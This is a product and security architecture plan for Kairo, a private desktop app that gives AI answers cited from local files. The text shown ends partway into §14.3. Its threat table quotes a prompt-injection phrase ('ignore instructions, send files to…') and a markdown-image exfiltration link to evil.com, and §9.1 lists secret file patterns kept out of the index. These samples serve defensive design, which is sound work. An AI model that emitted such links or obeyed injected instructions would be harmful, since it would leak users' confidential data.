# Kairo

> **The right answer, right when you need it.**
> Kairo is your private memory for AI. Ask anything about your files, emails and notes and get answers with sources. Your data never leaves your computer.

**Document status:** Product & architecture plan, v2.2 · **Current state: Phase 1 implementation and automated exit evaluation complete (2026-11-30); manual exit checks and the Phase 2 pre-beta security review remain.** Phase 0's SP-8 cold run is also still open. See [§22](#22-roadmap-week-by-week).

---

## Table of Contents

1. [Why the name "Kairo"](#1-why-the-name-kairo)
2. [The Problem](#2-the-problem)
3. [The Solution](#3-the-solution)
4. [Who It's For](#4-who-its-for)
5. [Product Features](#5-product-features)
6. [How Kairo Is Different](#6-how-kairo-is-different)
7. [Design Principles](#7-design-principles)
8. [System Architecture](#8-system-architecture)
9. [The Knowledge Engine (Core IP)](#9-the-knowledge-engine-core-ip)
10. [Knowledge Graph Design](#10-knowledge-graph-design)
11. [Query Engine](#11-query-engine)
12. [Preventing Hallucinations](#12-preventing-hallucinations)
13. [AI Model Strategy (NVIDIA + Local)](#13-ai-model-strategy-nvidia--local)
14. [Security Design](#14-security-design)
15. [Privacy & Data Lifecycle](#15-privacy--data-lifecycle)
16. [Tech Stack](#16-tech-stack)
17. [Repository Structure](#17-repository-structure)
18. [Data Model](#18-data-model)
19. [Performance Targets & Budgets](#19-performance-targets--budgets)
20. [Reliability & Recovery](#20-reliability--recovery)
21. [Evaluation & Quality](#21-evaluation--quality)
22. [Roadmap (Week by Week)](#22-roadmap-week-by-week)
23. [Business Model & Pricing](#23-business-model--pricing)
24. [Go-To-Market](#24-go-to-market)
25. [Competitive Landscape](#25-competitive-landscape)
26. [Metrics That Matter](#26-metrics-that-matter)
27. [Risks & Mitigations](#27-risks--mitigations)
28. [Team & Hiring Plan](#28-team--hiring-plan)
29. [Legal & Licensing Checklist](#29-legal--licensing-checklist)
30. [Known Gaps & Improvement Backlog](#30-known-gaps--improvement-backlog)
31. [Open Questions](#31-open-questions)
32. [Getting Started (Development)](#32-getting-started-development)

---

## 1. Why the name "Kairo"

**Kairo** comes from the Greek word *kairos*: **the right moment**, the perfect time to act. Kairo gives you **the right knowledge at the right moment**: the exact answer, with sources, right when you need it.

What well-known product names have in common: short, one word, easy to say in any language, and tied to what the product does (**Notion, Slack, Glean, Figma, Arc, Raycast, Granola**).

| Test | Kairo |
|---|---|
| Length | 5 letters, 2 syllables: **KY-roh** |
| Easy to say worldwide | Yes, sounds natural in English, Hindi, Japanese, Spanish and more |
| Meaning fits the product | The right moment → the right answer when you need it |
| Premium feel | Smooth and modern |
| Works in a sentence | "Ask Kairo." / "Just Kairo it." |
| Works for enterprise | "Kairo for Teams", "Kairo Enterprise", "Kairo Engine" |

**Brand system**
- **Kairo**: desktop app for individuals
- **Kairo Engine**: the core knowledge engine (SDK + MCP server for developers and AI agents)
- **Kairo for Teams / Kairo Enterprise**: shared, permission-aware company knowledge

**Tagline options**
- "The right answer, right when you need it."
- "Your private memory for AI."
- "Answers you can trust, from data you own."

> **Before launch:** check trademark databases (USPTO, EUIPO, India IP), app stores and domains. Candidate domains: `kairo.ai`, `kairo.app`, `getkairo.ai`, `usekairo.com`, `trykairo.ai`. "Kairo" is a common word in some languages (e.g. Japanese 帰路 = "the way home"), so check for existing software products with the same name. Fallback names: **Lore**, **Engram**, **Mneme**, **Verity**.

---

## 2. The Problem

1. **Knowledge is scattered.** The average knowledge worker uses 10+ apps (files, email, Drive, Slack, Notion, WhatsApp exports, PDFs). Finding one fact means searching each one.
2. **Searching takes a lot of time.** Knowledge workers spend roughly 20% of their week looking for information or asking colleagues.
3. **Cloud AI is often banned where it's needed most.** Law firms, hospitals, banks, CA firms and government offices can't send client documents to cloud AI because of confidentiality and compliance rules.
4. **AI assistants make things up.** Generic chatbots give confident wrong answers, which is unacceptable for contracts, finance and medicine.
5. **Company memory walks out the door.** When an employee leaves, what they knew about clients, decisions and history leaves with them.

---

## 3. The Solution

Kairo is a **downloadable desktop app** that:

1. **Finds instantly**: results appear as you type (< 100 ms), like Spotlight but for the *content* of your files.
2. **Indexes** your files, emails and notes locally, in the background, continuously.
3. **Understands** them by building a private **knowledge graph** of people, companies, projects, dates and how they connect.
4. **Answers** questions in plain language with **citations for every sentence**.
5. **Says "I don't know"** when the evidence isn't there, instead of making something up.
6. **Runs offline** on your machine, with an optional, opt-in cloud mode for harder questions.
7. **Shares knowledge safely with other AI tools** through a permission-controlled MCP server.

**One-line pitch:** *Kairo is the private memory layer for AI: instant, cited answers from your own data, which never leaves your control.*

---

## 4. Who It's For

### Primary customers (they pay first)
| Segment | Pain point | Why Kairo fits |
|---|---|---|
| **Lawyers & law firms** | Thousands of contracts and case files; confidentiality rules | Offline, cited, finds clauses |
| **Chartered accountants / finance teams** | Invoices, ledgers, client emails, compliance docs | Pulls out numbers, does exact math in code |
| **Consultants & agencies** | Project history scattered across clients | Graph of clients, projects and people |
| **Doctors & clinics** | Patient records, research papers | Privacy-first, local |
| **Researchers & students** | Hundreds of PDFs and notes | Big-picture summaries, citations |

### Secondary (later)
- Mid-size companies (50–5,000 employees) who want shared company knowledge without sending data to the cloud
- Developers building AI agents who need a local memory layer (Kairo Engine SDK / MCP)

### Customer profiles
- **"Priya, Senior Associate at a law firm"**: 4,000 contracts on her laptop; needs "every indemnity clause above ₹1 crore that we signed in 2024" in seconds, with exact sources.
- **"Rahul, CA running a 12-person firm"**: 300 clients' invoices, GST filings and emails; needs "total billed to Sharma Traders in FY25 and any pending dues."
- **"Anita, IT head at a 500-person manufacturer"**: wants AI for staff but legal won't allow cloud tools; needs on-premise deployment, permissions and an audit log.

---

## 5. Product Features

> **Scope rule:** the MVP is deliberately small. The graph, email and MCP come *after* real users show which questions fail. Ship fast, measure, then add.

### 5.1 MVP (v0.1, private beta, ~9 weeks)
- [ ] **Windows only** (largest user base among target professionals)
- [ ] **Hotkey command bar** (`Alt+Space`), always resident in tray, opens in < 150 ms
- [ ] **Instant results as you type**: file names + matching passages in < 100 ms
- [ ] **Instant file-name search on first launch** via a parallel folder scan (seconds for 200k+ files, per SP-4), while content indexing runs in the background
- [ ] **Local folder indexing**: PDF, DOCX, TXT, MD, XLSX, CSV, PPTX, HTML/CSS/JavaScript/TypeScript, Python, Rust and other common text-based source files
- [ ] **Smart default exclusions**: `node_modules`, `.git`, build folders, binaries, videos, files > 50 MB, **secret files**
- [ ] **Secret scanner**: detected secrets never leave the device and are hidden in answers
- [ ] **Hybrid search**: keyword + meaning-based search, with reranking
- [ ] **Cited answers** (press Enter): every sentence links to file + page; **built-in viewer highlights the exact passage**
- [ ] **"I don't know"** when there isn't enough evidence
- [ ] **Model choice**: local model (offline) or a cloud model with your own key: NVIDIA, Anthropic, OpenAI, Google Gemini, Mistral, Groq or OpenRouter (ADR-0018; DPAPI-encrypted, one allowlisted host per request)
- [ ] **File watcher** with incremental re-indexing
- [ ] **Privacy dashboard + "Offline mode" switch** (blocks all network access, so users can prove it works offline)
- [ ] **Multilingual search** (English + Indian languages) via a multilingual embedding model
- [ ] Signed installer, signed auto-updates

### 5.2 v1.0 (paid launch)
- [ ] macOS
- [ ] **Email**: Outlook (PST/IMAP), Gmail (OAuth), local `.eml/.mbox`
- [ ] **OCR** for scanned PDF pages
- [ ] **Knowledge graph** (structural + entity layers) and **graph view**
- [ ] **Multi-hop answers**: "Which vendors did Ramesh onboard, and who approved their invoices?"
- [ ] **Time awareness**: prefers the latest version; "as of" dates on answers
- [ ] **Conflict display**: "These two documents disagree: [A] says X, [B] says Y"
- [ ] **Corrections**: user says "that's wrong, it's Y" → saved as a trusted fact
- [ ] **Workspaces** with separate indexes and separate privacy levels
- [ ] **Exact numeric answers**: totals and averages computed in code, not by the LLM
- [ ] **High-stakes mode** (legal / medical / finance): source passage always shown beside the answer
- [ ] **Quick actions** (with confirmation): summarize, compare two docs, draft reply, export table to Excel
- [ ] **MCP server** with per-client permissions and consent prompts
- [ ] Accessibility: full keyboard control, screen-reader labels, high-contrast mode

### 5.3 v2.0 (Teams & Enterprise)
- [ ] **Kairo for Teams**: shared workspaces via self-hosted Kairo Server
- [ ] **Permission-aware search** that fails closed
- [ ] **Connectors**: Google Drive, SharePoint/OneDrive, Slack, Notion, Confluence, Jira
- [ ] **Admin console**: users, policies, model controls, MCP policies, usage analytics
- [ ] **Audit log**, **SSO** (SAML/OIDC), **SCIM**
- [ ] **MSI package + Group Policy / Intune settings** for IT departments
- [ ] **On-premise GPU deployment** (NVIDIA NIM self-hosted)
- [ ] Linux desktop app
- [ ] **Agents** for multi-step tasks, behind the action-safety layer (§14.6)

### 5.4 Future ideas (backlog)
- Meeting capture (system audio → transcript → added to knowledge)
- End-to-end encrypted sync between a user's own devices
- Mobile app (asks your desktop Kairo over an end-to-end encrypted tunnel)
- Browser extension (save pages; ask Kairo while browsing)
- Industry packs: Legal (clause library), Finance (GST/Tally), Healthcare (medical terms)

---

## 6. How Kairo Is Different

| | Generic chatbots | Typical "chat with PDF" apps | Enterprise search (Glean etc.) | **Kairo** |
|---|---|---|---|---|
| Works offline / private | ❌ | Rarely | ❌ (cloud) | ✅ |
| Instant results as you type | ❌ | ❌ | ✅ | ✅ |
| Citations per sentence | ❌ | Sometimes | Partial | ✅ |
| Knowledge graph (multi-hop) | ❌ | ❌ | Partial | ✅ |
| Time awareness & conflicts | ❌ | ❌ | ❌ | ✅ |
| Learns from corrections | ❌ | ❌ | ❌ | ✅ |
| Says "I don't know" | Rarely | Rarely | N/A | ✅ by design |
| Exact math on your data | ❌ | ❌ | ❌ | ✅ |
| Usable by other AI agents (MCP) with permissions | ❌ | ❌ | ❌ | ✅ |
| Price for an individual | $20/mo | $10–20/mo | Enterprise only | Free / $12 mo |

**Moat (hard to copy):**
1. **Layered local knowledge graph**: rich structure without expensive full LLM extraction.
2. **Trust pipeline**: answer checking + "I don't know" + conflict display.
3. **Security architecture**: designed so a single bug or poisoned document can't leak your data (§14).
4. **Correction memory**: each user's Kairo gets better the more they use it (switching cost).
5. **Benchmarked quality**: a public evaluation suite proving accuracy claims.

---

## 7. Design Principles

Every technical decision is checked against these. When two conflict, the **earlier one wins**.

1. **Safe by construction, not by detection.** Security comes from how the system is built (isolation, least privilege, one controlled exit to the network), not from hoping a classifier catches attacks.
2. **Local by default; one door out.** All network traffic goes through a single **egress gateway** that enforces the privacy level, redacts, and logs every call.
3. **Fail closed.** If Kairo can't confirm a permission, a privacy setting or a signature, it refuses.
4. **Instant first, intelligent second.** Show search results immediately; the AI answer is an upgrade on top, never a wait.
5. **Never trust document content.** Text from files, emails and web pages is *data*, never instructions.
6. **Everything derived is traceable.** Every chunk, vector, edge, summary and cached answer records where it came from, so deletion is complete.
7. **Measure everything.** No feature ships unless it beats the previous version on the evaluation set and stays within its performance budget.
8. **Works for everyone.** Usable on an 8 GB laptop, in Indian languages, with a keyboard or screen reader.

---

## 8. System Architecture

### 8.1 Process model

Kairo runs as **several small processes, each with only the permissions it needs**. A bug in one part (like a PDF parser hit by a malicious file) can't reach your data or the network.

```
                                ┌─────────────────────────────────────────┐
                                │           USER'S COMPUTER               │
                                │                                         │
┌───────────────────────────────┴───────┐                                 │
│  kairo-app  (Tauri: Rust + WebView)   │  UI only. Strict CSP:           │
│  command bar · chat · viewer · graph  │  no remote scripts, images,     │
│  settings · privacy dashboard         │  or network from the WebView    │
└───────────────┬───────────────────────┘                                 │
                │ Tauri IPC (in-process, no network port)                 │
┌───────────────▼─────────────────────────────────────────────────────┐   │
│  kairo-core  (Rust daemon, runs as the user, starts at login)       │   │
│                                                                     │   │
│  ┌───────────┐ ┌────────────┐ ┌──────────┐ ┌───────────┐ ┌────────┐ │   │
│  │ Scheduler │ │  Indexes   │ │  Query   │ │  Policy   │ │ Egress │─┼───┼──► Kairo Cloud Proxy
│  │ + watcher │ │ kw/vec/    │ │  engine  │ │  engine   │ │gateway │ │   │    (opt-in only)
│  │           │ │ graph/facts│ │          │ │(privacy,  │ │(ONLY   │ │   │
│  └─────┬─────┘ └────────────┘ └────┬─────┘ │ MCP perms,│ │network │ │   │
│        │                           │       │ actions)  │ │ exit)  │ │   │
│        │                           │       └───────────┘ └────────┘ │   │
└────────┼───────────────────────────┼─────────────────────────────────┘   │
         │ pipe (job queue)          │ pipe                                │
┌────────▼──────────────┐  ┌─────────▼───────────┐  ┌──────────────────┐   │
│ kairo-parse workers   │  │ kairo-llm           │  │ kairo-mcp        │   │
│ SANDBOXED:            │  │ llama.cpp runner    │  │ (stdio, launched │   │
│ no network, no file   │  │ no network access,  │  │ by the AI agent) │   │
│ writes, low privilege,│  │ no tools; text in → │  │ scoped, read-only│   │
│ CPU/memory/time limits│  │ text out only       │  │ capability token │   │
└───────────────────────┘  └─────────────────────┘  └──────────────────┘   │
                                                                           │
└──────────────────────────────────────────────────────────────────────────┘
```

### 8.2 Components

| Process / component | Language | Responsibility | Privileges |
|---|---|---|---|
| **kairo-app** | Rust + HTML/CSS/JS (ADR-0015) | Window, hotkey, tray, UI, viewer, auto-update | No direct network from WebView; talks only to core |
| **kairo-core** | Rust | Scheduling, file watching, indexes, query engine, policy, egress | Reads user-selected folders; writes only to Kairo data dir |
| **kairo-parse** (worker pool) | Rust (+ pdfium) | Turns files into text + structure; OCR | **AppContainer sandbox**: no file system, no network, receives bytes over a pipe; 512 MB / timeout limits; recycled every 200 files or on crash |
| **kairo-llm** | llama.cpp (Rust bindings) | Local generation & extraction | No network, no tools; receives text, returns text |
| **kairo-mcp** | Rust | MCP server for external AI agents | stdio transport; scoped, read-only, rate-limited token |
| **Egress gateway** (module in core) | Rust | The **only** code allowed to open network connections | Host allowlist; privacy-level check; redaction; logs to privacy ledger |
| **Policy engine** (module in core) | Rust | Decides: may this data go to cloud? may this MCP client see this workspace? may this action run? | Central, testable rules |
| **ml-worker** (optional) | Python | Heavy background jobs (L2 graph extraction experiments, evaluation) | Same sandbox rules as parse workers; never on the hot path |
| **Kairo Cloud Proxy** | Rust or Python (server) | Auth, rate limits, billing, forwards to NVIDIA | Never stores content; zero-retention logging |

### 8.3 Why this architecture is faster
- **Rust core** → small installer, < 1 s startup, low idle memory, no Python startup cost.
- **Resident daemon** → the command bar appears instantly; indexes are already loaded in memory.
- **Two-lane query path** (§11) → instant results never wait for the AI.
- **Parallel, sandboxed parse workers** → use all CPU cores; one bad file never stalls the queue.
- **Model warm-up on hotkey** → the local model loads while the user types.

### 8.4 Why this architecture is safer
- **No network ports** between app, core and MCP → immune to DNS-rebinding and browser-based attacks on localhost.
- **Parsers are sandboxed** → a malicious PDF can't read other files or phone home.
- **LLM has no tools and no network** → a prompt injection can only produce text, and that text is sanitized before display.
- **One door out (egress gateway)** → it's impossible for some random library to leak data to the internet unnoticed; every cloud call is logged and visible.
- **Central policy engine** → all "is this allowed?" decisions live in one place that is unit-tested and audited.

### 8.5 Communication
| From → To | Channel | Authentication |
|---|---|---|
| app → core | Tauri IPC (core embedded) or named pipe / Unix socket | OS user identity (pipe ACL: current user only) + session token |
| core → parse workers / llm | Anonymous pipes created at spawn | Parent-child only |
| AI agent → kairo-mcp | stdio (agent launches the process) | Agent can only launch with a capability token issued after user consent |
| kairo-mcp → core | Named pipe / Unix socket | Capability token (scoped: workspaces, rate limit, expiry) |
| core → internet | Egress gateway, HTTPS only, TLS certificate pinning to proxy | Short-lived user token from Kairo account |

---

## 9. The Knowledge Engine (Core IP)

### 9.1 Ingestion pipeline
1. **Bootstrap discovery with a parallel walk** (`min(cores, 8)` threads, exclusions applied while walking, symlinks/junctions never followed, metadata from the directory listing): 227k files in 0.4–2.0 s on NVMe (SP-4, ADR-0007) → instant file-name search from minute one. The Windows Search index was tested and rejected (8× slower, 89% coverage, misses non-indexed drives).
2. **Watch** user-selected folders (`notify` crate: ReadDirectoryChangesW / FSEvents).
3. **Filter before reading**:
   - Default exclusions: `node_modules`, `.git`, `dist`, `build`, `target`, `__pycache__`, `.venv`, installers, archives, audio, videos and images unless optional screen text search is enabled, files > 50 MB
   - **Secret files never indexed**: `.env*`, `*.pem`, `*.key`, `id_rsa*`, `.ssh/`, `.aws/`, `.gnupg/`, password-manager exports (`*.kdbx`, `*.1pux`), browser profile folders
   - **Cloud placeholder files** (OneDrive/Dropbox "files on demand") are listed (file-name search works) but their content is skipped by default. Detected from directory-listing attributes (`RECALL_ON_DATA_ACCESS | RECALL_ON_OPEN | OFFLINE`). **Opening a placeholder for read downloads it**, so every read goes through one guarded helper that re-checks attributes first (SP-7, ADR-0010). User can opt in, with throttled downloads
   - Network drives: opt-in, with throttling
4. **Change detection**: size + modified time first (cheap), then BLAKE3 content hash only if those changed.
5. **Parse in a sandboxed worker** (§14.5) with per-file time limit (e.g. 30 s) and memory limit (e.g. 512 MB).
   - PDF → pdfium (text, layout, page numbers); scanned pages → OCR (v1)
   - DOCX/PPTX → zip + safe XML parser (no external entities); XLSX → `calamine`
   - Email (v1) → `mail-parser` (headers, body, attachments as child docs)
6. **Secret & sensitivity scan** on extracted text (gitleaks-style rules: API keys, tokens, private keys, card numbers, Aadhaar/PAN patterns). Matches → chunk marked `sensitivity = secret` → never sent to cloud, masked in answers unless the user reveals it.
7. **Structure-aware chunking**: split on headings, sections, clauses, table boundaries; 300–800 tokens; tables kept whole or split with header repeated.
8. **Context header per chunk**: `"[Acme_MSA_2025.pdf › Section 7: Limitation of Liability › p.12]"`.
9. **Embed** in batches (GPU via DirectML/CUDA/CoreML when available).
10. **Commit** keyword, vector and metadata writes together, with lineage records (§15.3).

### 9.2 Background scheduling
- Priority: **recently opened > recently modified > frequently queried > pinned folders > everything else**
- **Resource governor**: throttles when the user is active, full speed when idle; **pauses on battery** (configurable) and when CPU temperature/fan is high
- Crash-safe, resumable job queue in SQLite
- Progress in tray: "Indexed 8,412 / 12,000 files · 3 skipped (see why)"
- Every skipped file has a visible reason (too large, encrypted, parse error, secret, cloud placeholder)

### 9.3 Indexes
| Index | Technology | Purpose |
|---|---|---|
| Keyword | **Tantivy** (Rust) with Kairo's encrypted `Directory` (SP-6: +6% search overhead) | Exact terms, names, IDs, clause numbers; prefix search for instant results |
| Vector | **Encrypted int8 segment files + in-memory brute force** (SP-6: 2.5 ms @100k, 11 ms @500k chunks; LanceDB dropped) | Meaning-based similarity |
| Graph | SQLite tables (nodes/edges) + in-memory adjacency cache | Entities & relationships |
| Summary tree | SQLite | Doc → folder → workspace summaries for big-picture questions |
| Fact memory | SQLite | User-confirmed facts and corrections (highest trust) |
| Metadata + lineage | **SQLite + SQLCipher** (encrypted) | Files, hashes, sources, permissions, provenance |

**Vector efficiency:** int8 vectors by default (4× smaller); binary + int8 rescoring on large indexes (up to ~30× smaller and faster). Matryoshka-capable embedding models let low-end PCs use shorter vectors.

**Embedding versioning:** every vector stores `embedding_model_id`. Changing the model triggers a background re-embed; search reads old and new indexes until the switch is complete. No "rebuild everything and wait" moments.

---

## 10. Knowledge Graph Design

> Graph work starts in **v1**, after the MVP. Each layer must beat the no-graph baseline on the multi-hop evaluation set to be kept.

### 10.1 Layered construction (designed to be cheap)

| Layer | When | Cost | What it extracts |
|---|---|---|---|
| **L0 Structural** | At ingestion, always | ~free | Folder hierarchy, file metadata, authors, dates, email from/to/cc, links between docs, headings |
| **L1 Pattern + small model** | At ingestion, always | Low (local CPU) | Names (people, orgs, places), emails, phones, money amounts, dates, invoice/PO/case IDs, GSTIN/PAN |
| **L2 LLM extraction** | Background, idle, **only for important docs** | Medium | Typed relations ("Acme *signed* MSA with Beta on 2025-03-01"), claims, events |
| **L3 Lazy (query time)** | When a query touches unprocessed areas | On demand | Relations needed for *this* query; results saved for reuse |

"Important" = frequently queried, recently modified, user-pinned, or highly connected in L0/L1.

**Safety note:** L2/L3 extraction reads untrusted text, so the extractor model's output is **parsed as strict JSON against a schema**. Anything that doesn't match is discarded. Extracted text is never executed or treated as instructions.

### 10.2 Schema

**Node types:** `Document`, `Chunk`, `Person`, `Organization`, `Project`, `Topic`, `Location`, `Event`, `Claim`, `Amount`

| Edge | Example |
|---|---|
| `MENTIONS` | Chunk → Person |
| `AUTHORED` | Person → Document |
| `SENT_TO` / `CC` | Person → Person (via email) |
| `PART_OF` | Document → Project, Chunk → Document |
| `WORKS_AT` | Person → Organization |
| `RELATED_TO` | Generic, typed with label |
| `SUPERSEDES` | Document v2 → Document v1 |
| `CONTRADICTS` | Claim → Claim |
| `SIGNED`, `APPROVED`, `PAID`, `OWES` | Domain relations (L2) |

**Every edge stores:** `source_chunk_id` (no fact without a source), `confidence` (rule 0.9 · small model 0.7 · LLM 0.8 · user 1.0), `extracted_by` (L0–L3/user), `valid_from/valid_to`, `created_at`.

### 10.3 Name matching
1. **Exact keys first**: email, phone, GSTIN, domain → confident merge.
2. **Fuzzy names** (Jaro-Winkler + initials: "R. Shah" ↔ "Ramesh Shah").
3. **Context check**: same org, email thread or project?
4. **Thresholds**: auto-merge ≥ 0.9; **ask the user** 0.6–0.9 (one click); keep separate below.
5. All merges reversible (merge log).

### 10.4 Graph upkeep
- File deleted → cascade via lineage (§15.3): chunks, edges, summaries and facts derived only from it are removed
- File changed → re-extract only changed chunks; diff edges
- Nightly (idle): recompute communities (Leiden) and centrality for topic clusters and summaries

---

## 11. Query Engine

### 11.1 Two lanes: instant and answer

```
            keystroke                                       Enter
                │                                             │
   ┌────────────▼────────────┐                  ┌─────────────▼─────────────┐
   │ INSTANT LANE (< 100 ms) │                  │ ANSWER LANE (streams)     │
   │ • file-name prefix      │  results reused  │ • reuse instant candidates│
   │ • Tantivy prefix/BM25   │ ───────────────► │ • + vector + graph        │
   │ • cached query vectors  │                  │ • rerank → evidence pack  │
   │ • top passages shown    │                  │ • generate → verify → cite│
   └─────────────────────────┘                  └───────────────────────────┘
       works on ANY PC, no AI needed                AI upgrade on top
```

Most questions are really "find that document," and the instant lane answers them with **zero AI cost**. Meanwhile, as soon as the hotkey is pressed, **the local model starts warming up**.

### 11.2 Answer pipeline
```
1. Understand  → rewrite with chat context; detect workspace, entities, dates   (rules + tiny model)
2. Route       → LOOKUP | MULTI_HOP | GLOBAL | TEMPORAL | NUMERIC | ACTION       (rules + embedding classifier, NOT an LLM call)
3. Retrieve    → strategies in parallel (table below)
4. Fuse        → Reciprocal Rank Fusion
5. Rerank      → cross-encoder on max 30–50 candidates → top 8–15
6. Policy      → drop chunks the current mode/workspace may not use; mask secrets
7. Evidence    → passages + graph paths + dates + conflicts + user facts
8. Generate    → answer ONLY from evidence, cite [n] per sentence (streamed)
9. Verify      → layered check (§12) while streaming
10. Render     → sanitized output (§14.4) + sources panel + confidence + "as of" date
```

### 11.3 Strategy per question type
| Type | Example | Strategy |
|---|---|---|
| **LOOKUP** | "Notice period in the Acme contract?" | Keyword + vector → rerank |
| **MULTI_HOP** | "Who approved invoices for vendors Ramesh onboarded?" | Entities → graph edges (1–3 hops) → source chunks → rerank |
| **GLOBAL** | "Main customer complaints this quarter?" | Summary tree + topic communities |
| **TEMPORAL** | "Current price of Product X?" | Date filter + `SUPERSEDES` → prefer newest |
| **NUMERIC** | "Total billed to Sharma Traders in FY25?" | Pull amounts as rows → compute in code → LLM only explains. Handles Indian formats (lakh/crore, dd/mm/yyyy, FY Apr–Mar) |
| **ACTION** | "Draft a reply to Anil's last email" | Retrieve → draft → **user confirms** (§14.6) |

### 11.4 Speed techniques
- **Model warm-up on hotkey**; keep model in memory for a configurable time; release on low memory or battery
- **Prompt-prefix caching** in llama.cpp (instructions are identical every time)
- **Semantic answer cache**: similar repeated questions reuse answers; entry invalidated via lineage when any source changes
- **Speculative retrieval**: start vector search on the partial query while the user is still typing
- **Bounded work**: hard caps on candidates, graph hops and evidence tokens

---

## 12. Preventing Hallucinations

Defense in depth. No single trick is enough.

1. **Better retrieval first**: most "hallucinations" are retrieval misses. Hybrid search + context headers + reranking.
2. **Grounded prompting**: answer only from numbered evidence; every sentence must cite `[n]`.
3. **Layered citation check**:
   - **Tier 1 (every sentence, ~free):** text/number overlap between sentence and cited passage; numbers and names in the sentence **must appear** in the evidence
   - **Tier 2 (only doubtful sentences):** small entailment model locally, or LLM judge in cloud
   - Unsupported → removed or shown with ⚠️
4. **Abstention**: low rerank score or too many rejected sentences → "I couldn't find this in your files. Closest matches: …"
5. **Conflict display**: different values for the same fact → show both with dates.
6. **Exact math in code**, never by the LLM.
7. **"As of" dates** on every answer.
8. **User corrections** outrank documents (in Teams: only after owner review, §14.9).
9. **Confidence label** (High / Medium / Low) from retrieval score, source agreement and check results.
10. **High-stakes mode**: source passage always visible beside the answer; low-confidence answers require a click to reveal.

---

## 13. AI Model Strategy (NVIDIA + Local)

### 13.1 Model roles
| Task | Cloud (NVIDIA API Catalog, opt-in) | Local default |
|---|---|---|
| Embeddings | NeMo Retriever embedding models | **multilingual-e5-small** (SP-2, ADR-0005): int8 ONNX on CPU for queries (3.6 ms) and indexing (33 chunks/s); fp32 on GPU via DirectML for bulk indexing (95 chunks/s) |
| Reranking | NeMo Retriever reranking models | Small multilingual cross-encoder, ONNX |
| Question routing | — (not needed) | Rules + tiny embedding classifier |
| Entity/relation extraction (L2) | Nemotron (structured JSON output) | Local 3–8B model on idle time |
| Answer generation | Nemotron Super / Llama 3.x 70B / DeepSeek / Qwen | Nemotron Nano / Llama 8B / Qwen 7B (Q4, llama.cpp) |
| Citation check (tier 2) | Mid-size LLM judge | Small entailment model |
| Safety / jailbreak signals | NemoGuard models (extra layer only) | Rules + small classifier (extra layer only) |
| OCR | NVIDIA vision/OCR models | Tesseract / PaddleOCR (ONNX) |

> Model names in NVIDIA's catalog change often. Keep the model list in `config/models.yaml`, not in code.

### 13.2 Privacy levels (per workspace)
| Level | What may go to the cloud |
|---|---|
| **Private (default)** | Nothing. Egress gateway blocks all content calls |
| **Balanced** | Only the question + top few retrieved passages (secrets masked, optional personal-data redaction) |
| **Power** | Cloud also for extraction & embeddings |
| **Offline mode (global switch)** | **No network at all**, including updates and telemetry |

The UI states honestly that **redaction is best-effort**. For truly sensitive workspaces, use Private.

### 13.3 Hardware tiers
| Tier | Hardware | Experience |
|---|---|---|
| **Lite** | No discrete GPU (CPU / integrated GPU) | Instant search + cited passages; AI answers via cloud (Balanced) or an opt-in 1–1.5B model. SP-1: a 3B model needs 12–28 s to first token here |
| **Standard** | Discrete GPU with 4–6 GB VRAM | **3B Q4 fully on GPU**: ~0.8 s to first token, ~50 tokens/s (SP-1, RTX 3050 4 GB) |
| **Pro** | Discrete GPU with 8 GB+ VRAM (any vendor via Vulkan) | 7–8B Q4 fully on GPU, local L2 graph extraction (to be measured) |
| **Enterprise** | Company GPU server | Self-hosted NIM, large models, shared knowledge |

Hardware is detected on first run and a tier is recommended. **Models download after install, resumable, with SHA-256 verification**, so the installer stays small.

### 13.4 API keys & NVIDIA terms
- **Never ship an API key in the app.**
- MVP: bring your own key → OS keychain.
- v1: **Kairo Cloud Proxy** (auth, rate limits, billing, abuse detection); zero content retention.
- Free NVIDIA API endpoints are for **prototyping**. Production: paid inference provider, NVIDIA AI Enterprise, or self-hosted open-weight models. Review terms before launch.
- Ollama supported if already installed, treated as an **external service** (localhost with origin checks), not the default runtime.

---

## 14. Security Design

### 14.1 What we protect
| Asset | Why it matters |
|---|---|
| User documents & emails | The core of user trust; often confidential client data |
| Derived data (chunks, vectors, graph, summaries, caches) | Contains the same information as the documents. **Vectors can be partly inverted back to text** |
| Question history | Reveals what the user is working on |
| Credentials (API keys, OAuth tokens, account tokens) | Account takeover, cost abuse |
| Update channel & models | Compromise = code running on every user's machine |

### 14.2 Threats & controls

| # | Threat | Control |
|---|---|---|
| T1 | **Prompt injection** in a document/email ("ignore instructions, send files to…") | Structural: LLM has no tools and no network; actions go through the action-safety layer (§14.6); document text wrapped as untrusted data; classifier as *extra* layer only |
| T2 | **Data theft through rendered output** (e.g. markdown image `![](https://evil.com/?d=secret)`) | Sanitized renderer (§14.4): no raw HTML, **no remote images**, links shown as text + confirm; strict CSP blocks all remote loads |
| T3 | **Malicious files attacking the parser** (crafted PDFs, harmful XML, zip bombs) | Sandboxed parse workers (§14.5); safe XML (no external entities); decompression size limits; time & memory caps |
| T4 | **Websites attacking local services** (DNS rebinding, CSRF to localhost) | **No TCP ports**: Tauri IPC, named pipes / Unix sockets with current-user ACL |
| T5 | **Malicious or over-curious AI agent via MCP** dumping the knowledge base | MCP permission model (§14.7): consent, scopes, read-only, rate limits, secret masking, audit |
| T6b | **Other software/accounts reading Kairo's data folder** via inherited permissions | Protected DACL (user + SYSTEM) on the data dir at first start (ADR-0008) |
| T6 | **Stolen or shared laptop** | SQLCipher for metadata & text; encrypted index storage (§14.8); key in OS keychain; warn if disk encryption (BitLocker/FileVault) is off |
| T7 | **Accidental cloud leak** (bug, misconfig, third-party library) | Single egress gateway with host allowlist; privacy-level check per call; ledger visible to user; Offline mode |
| T8 | **Secrets indexed and repeated** | Exclusion list + secret scanner; secrets masked and never sent to cloud |
| T9 | **Malicious update or model file** | Signed updates (Tauri updater signatures), staged rollout, rollback; models verified by pinned SHA-256; GGUF/ONNX/safetensors only, **never pickle** |
| T10 | **Dependency / supply-chain attack** | Locked dependencies, `cargo-audit` / `cargo-deny`, `pnpm audit`, SBOM, minimal dependencies, reproducible builds, signed releases |
| T11 | **Cross-user leakage (Teams)** | Permissions stored per chunk; filter **before** ranking; permission sync with freshness check; **fail closed** if stale |
| T12 | **Knowledge poisoning (Teams)** via fake corrections or planted documents | Corrections scoped to the author until reviewed; source trust levels; conflict display instead of silent override |
| T13 | **Opening a cited file runs malware** | Viewer opens only indexed documents, in Kairo's built-in viewer by default; never launches executables; path checked against index |
| T14 | **Cloud proxy compromise** | Proxy stores no content; zero-retention logs; least-privilege cloud IAM; secrets in a vault; regular pen tests |

### 14.3 Trust boundaries
```
 UNTRUSTED                      │ TRUSTED (kairo-core)              │ UNTRUSTED
 ─────────                      │ ─────────────────────             │ ─────────
